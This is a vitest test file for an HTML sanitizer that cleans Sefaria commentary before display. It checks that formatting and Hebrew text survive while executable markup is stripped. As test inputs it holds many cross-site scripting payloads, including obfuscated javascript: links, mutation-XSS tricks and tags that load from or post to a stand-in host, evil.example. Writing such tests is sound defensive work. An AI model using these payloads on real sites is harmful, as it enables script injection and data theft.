// @vitest-environment jsdom
import { isSafeHref, isSafeImageSrc, sanitizeHtml } from '@corpus/core/text/sanitizeHtml';
import { afterEach, describe, expect, it, vi } from 'vitest';

// The commentary panels put Sefaria's HTML, and a model's translation of it, on
// the page as HTML. These tests pin the two promises of the cleaner that sits
// in front of them: nothing that can run code survives, and the formatting the
// commentaries really use does.

/** Put cleaned HTML on a page the way the app does, and report anything that
 *  could run or load. */
function mount(html: string): HTMLElement {
  const host = document.createElement('div');
  host.innerHTML = sanitizeHtml(html);
  return host;
}

function handlerAttributes(root: HTMLElement): string[] {
  const found: string[] = [];
  for (const el of [root, ...root.querySelectorAll('*')]) {
    for (const attr of el.attributes) {
      if (attr.name.toLowerCase().startsWith('on')) found.push(`${el.tagName}.${attr.name}`);
    }
  }
  return found;
}

afterEach(() => {
  vi.unstubAllGlobals();
});

describe('sanitizeHtml removes anything that can run code', () => {
  it('removes a script tag and what is inside it', () => {
    const out = sanitizeHtml('before<script>alert(1)</script>after');
    expect(out).toBe('beforeafter');
  });

  it('removes a script tag in any letter case, with attributes', () => {
    const out = sanitizeHtml('a<ScRiPt src="https://evil.example/x.js"></sCrIpT>b');
    expect(out).not.toMatch(/script/i);
    expect(out).toBe('ab');
  });

  it('removes on* handlers from tags it keeps', () => {
    const host = mount(
      '<b onclick="alert(1)" onmouseover="alert(2)" ONFOCUS="alert(3)">text</b>' +
        '<span onpointerdown=alert(4)>more</span>',
    );
    expect(handlerAttributes(host)).toEqual([]);
    expect(host.querySelector('b')?.textContent).toBe('text');
    expect(host.textContent).toBe('textmore');
  });

  it('removes an image that only exists to run its error handler', () => {
    const host = mount('<img src=x onerror="alert(1)">caption');
    expect(host.querySelector('img')).toBeNull();
    expect(handlerAttributes(host)).toEqual([]);
    expect(host.textContent).toBe('caption');
  });

  it('removes svg, math, iframe, object, embed, style, form and their contents', () => {
    const host = mount(
      [
        '<svg onload="alert(1)"><script>alert(2)</script><a href="javascript:alert(3)">x</a></svg>',
        '<math><mtext><script>alert(4)</script></mtext></math>',
        '<iframe src="javascript:alert(5)"></iframe>',
        '<iframe srcdoc="<script>alert(6)</script>"></iframe>',
        '<object data="https://evil.example/x.swf"></object>',
        '<embed src="https://evil.example/x.swf">',
        '<style>*{background:url(https://evil.example/track)}</style>',
        '<form action="https://evil.example/steal"><input name="q"><button>go</button></form>',
        '<link rel="stylesheet" href="https://evil.example/x.css">',
        '<meta http-equiv="refresh" content="0;url=https://evil.example">',
        '<base href="https://evil.example/">',
        'kept',
      ].join(''),
    );
    expect(
      host.querySelectorAll(
        'svg,math,iframe,object,embed,style,form,input,button,link,meta,base,script',
      ),
    ).toHaveLength(0);
    expect(host.textContent).toBe('kept');
    expect(host.innerHTML).not.toMatch(/evil\.example|alert/);
  });

  it('removes a javascript: link target, however it is disguised', () => {
    const targets = [
      'javascript:alert(1)',
      'JaVaScRiPt:alert(1)',
      ' javascript:alert(1)',
      'java\tscript:alert(1)',
      'java\nscript:alert(1)',
      '\u0001javascript:alert(1)',
      'vbscript:msgbox(1)',
      'data:text/html,<script>alert(1)</script>',
      '//evil.example/x',
    ];
    for (const target of targets) {
      const a = document.createElement('a');
      a.setAttribute('href', target);
      a.textContent = 'link';
      const host = mount(a.outerHTML);
      const kept = host.querySelector('a');
      expect(kept?.textContent, target).toBe('link');
      expect(kept?.hasAttribute('href'), target).toBe(false);
    }
  });

  it('removes inline style, id, name and data attributes', () => {
    const host = mount(
      '<span style="position:fixed;inset:0" id="root" name="x" data-ref="y" class="keep">t</span>',
    );
    const span = host.querySelector('span');
    expect(span?.getAttributeNames()).toEqual(['class']);
    expect(span?.className).toBe('keep');
  });

  it('removes comments', () => {
    expect(sanitizeHtml('a<!-- <script>alert(1)</script> -->b')).toBe('ab');
  });

  it('keeps the text of a tag it does not know and drops the tag', () => {
    const host = mount('<font color="red" onclick="alert(1)">red <marquee>moving</marquee></font>');
    expect(host.querySelector('font,marquee')).toBeNull();
    expect(handlerAttributes(host)).toEqual([]);
    expect(host.textContent).toBe('red moving');
  });

  it('survives markup built to be reassembled by a naive stripper', () => {
    const tricky = [
      '<scr<script>ipt>alert(1)</scr</script>ipt>',
      '<<script>script>alert(1)<</script>/script>',
      '<img src="x" onerror="alert(1)"',
      '<b title="</b><img src=x onerror=alert(1)>">t</b>',
      '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
      '<textarea></textarea><img src=x onerror=alert(1)>',
      '<a href="jav&#x09;ascript:alert(1)">x</a>',
      '<a href="&#106;avascript:alert(1)">x</a>',
      '<div><table><td><svg><script>alert(1)</script></svg></td></table></div>',
    ];
    for (const html of tricky) {
      const host = mount(html);
      expect(host.querySelectorAll('script,svg,iframe,noscript,textarea'), html).toHaveLength(0);
      expect(handlerAttributes(host), html).toEqual([]);
      for (const img of host.querySelectorAll('img')) {
        expect(isSafeImageSrc(img.getAttribute('src') ?? ''), html).toBe(true);
      }
      for (const a of host.querySelectorAll('a[href]')) {
        expect(isSafeHref(a.getAttribute('href') ?? ''), html).toBe(true);
      }
    }
  });

  it('gives the same result when cleaned twice', () => {
    const html =
      '<b onclick="x()">a</b><script>y()</script><i class="footnote">n</i><img src=x onerror=z()>';
    const once = sanitizeHtml(html);
    expect(sanitizeHtml(once)).toBe(once);
  });
});

describe('sanitizeHtml keeps the formatting commentaries use', () => {
  it('keeps bold, italic, small, sup, sub, underline, span and line breaks', () => {
    const html =
      '<b>דיבור המתחיל</b> <i>italic</i> <small>small</small> x<sup>1</sup> y<sub>2</sub> ' +
      '<u>u</u> <strong>s</strong> <em>e</em> <big>big</big><br>next line';
    expect(sanitizeHtml(html)).toBe(html);
  });

  it('keeps a real Sefaria comment exactly as it came', () => {
    const rashi =
      '<b>מאימתי קורין את שמע בערבין.</b> משעה שהכהנים נכנסים לאכול בתרומתן. ' +
      '<small>(ברכות דף ב ע"א)</small> כהנים שנטמאו וטבלו והעריב שמשן';
    expect(sanitizeHtml(rashi)).toBe(rashi);
  });

  it('keeps footnote markup with its classes', () => {
    const html =
      'text<sup class="footnote-marker">*</sup><i class="footnote">A note with <b>bold</b>.</i>';
    expect(sanitizeHtml(html)).toBe(html);
  });

  it('keeps direction, language and class on spans', () => {
    const html = '<span dir="rtl" lang="he" class="mam-spi-pe">{פ}</span>';
    const host = mount(html);
    const span = host.querySelector('span');
    expect(span?.getAttribute('dir')).toBe('rtl');
    expect(span?.getAttribute('lang')).toBe('he');
    expect(span?.className).toBe('mam-spi-pe');
    expect(span?.textContent).toBe('{פ}');
  });

  it('keeps Hebrew with vowels and cantillation untouched', () => {
    const text = 'בְּרֵאשִׁ֖ית בָּרָ֣א אֱלֹהִ֑ים';
    expect(sanitizeHtml(`<b>${text}</b>`)).toBe(`<b>${text}</b>`);
  });

  it('keeps paragraphs, lists and tables', () => {
    const html =
      '<p>one</p><ul><li>a</li><li>b</li></ul><table><tbody><tr><td colspan="2">c</td></tr></tbody></table>';
    expect(sanitizeHtml(html)).toBe(html);
  });

  it('keeps an ordinary link and makes it open safely in a new tab', () => {
    const host = mount(
      '<a class="refLink" href="https://www.sefaria.org/Berakhot.2a">Berakhot 2a</a>',
    );
    const a = host.querySelector('a');
    expect(a?.getAttribute('href')).toBe('https://www.sefaria.org/Berakhot.2a');
    expect(a?.getAttribute('target')).toBe('_blank');
    expect(a?.getAttribute('rel')).toBe('noopener noreferrer nofollow');
    expect(a?.className).toBe('refLink');
    expect(a?.textContent).toBe('Berakhot 2a');
  });

  it('keeps an in-page link and a link to another page on this site', () => {
    expect(mount('<a href="#note-1">1</a>').querySelector('a')?.getAttribute('href')).toBe(
      '#note-1',
    );
    expect(mount('<a href="/Berakhot/2a">x</a>').querySelector('a')?.getAttribute('href')).toBe(
      '/Berakhot/2a',
    );
  });

  it('keeps a diagram embedded as a bitmap, without its handlers', () => {
    const png =
      'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk';
    const host = mount(`<img src="${png}" alt="diagram" width="120" onload="alert(1)">`);
    const img = host.querySelector('img');
    expect(img?.getAttribute('src')).toBe(png);
    expect(img?.getAttribute('alt')).toBe('diagram');
    expect(img?.getAttribute('width')).toBe('120');
    expect(handlerAttributes(host)).toEqual([]);
  });

  it('drops a picture whose source is a script-capable or unknown kind', () => {
    for (const src of [
      'data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=',
      'data:text/html;base64,PHNjcmlwdD4=',
      'javascript:alert(1)',
      'http://plain.example/x.png',
      'x',
    ]) {
      expect(mount(`<img src="${src}">`).querySelector('img'), src).toBeNull();
    }
  });

  it('returns plain text unchanged', () => {
    const text = 'Rashi explains that the priests ate their terumah at nightfall.';
    expect(sanitizeHtml(text)).toBe(text);
  });

  it('keeps a typed less-than sign as text', () => {
    const host = mount('if a &lt; b and b &gt; c');
    expect(host.textContent).toBe('if a < b and b > c');
  });

  it('turns nothing into an empty string', () => {
    expect(sanitizeHtml('')).toBe('');
    expect(sanitizeHtml(null)).toBe('');
    expect(sanitizeHtml(undefined)).toBe('');
    expect(sanitizeHtml(42 as unknown as string)).toBe('');
  });
});

describe('sanitizeHtml without a browser parser', () => {
  it('shows the markup as text instead of trusting it', () => {
    vi.stubGlobal('DOMParser', undefined);
    const out = sanitizeHtml('<b onclick="alert(1)">x</b><script>alert(2)</script>');
    expect(out).not.toMatch(/[<>]/);
    expect(out).toContain('&lt;script&gt;');
  });
});

describe('isSafeHref', () => {
  it('accepts ordinary addresses', () => {
    for (const ok of [
      'https://www.sefaria.org/Berakhot.2a',
      'http://example.org',
      'mailto:someone@example.org',
      '/Berakhot/2a',
      '#note',
      '?tractate=Berakhot',
      'relative/path',
    ]) {
      expect(isSafeHref(ok), ok).toBe(true);
    }
  });

  it('refuses anything that is not one', () => {
    for (const bad of [
      'javascript:alert(1)',
      'JAVASCRIPT:alert(1)',
      'java\tscript:alert(1)',
      'data:text/html,x',
      'vbscript:x',
      'file:///etc/passwd',
      'blob:https://x/y',
      '//evil.example',
    ]) {
      expect(isSafeHref(bad), bad).toBe(false);
    }
  });
});
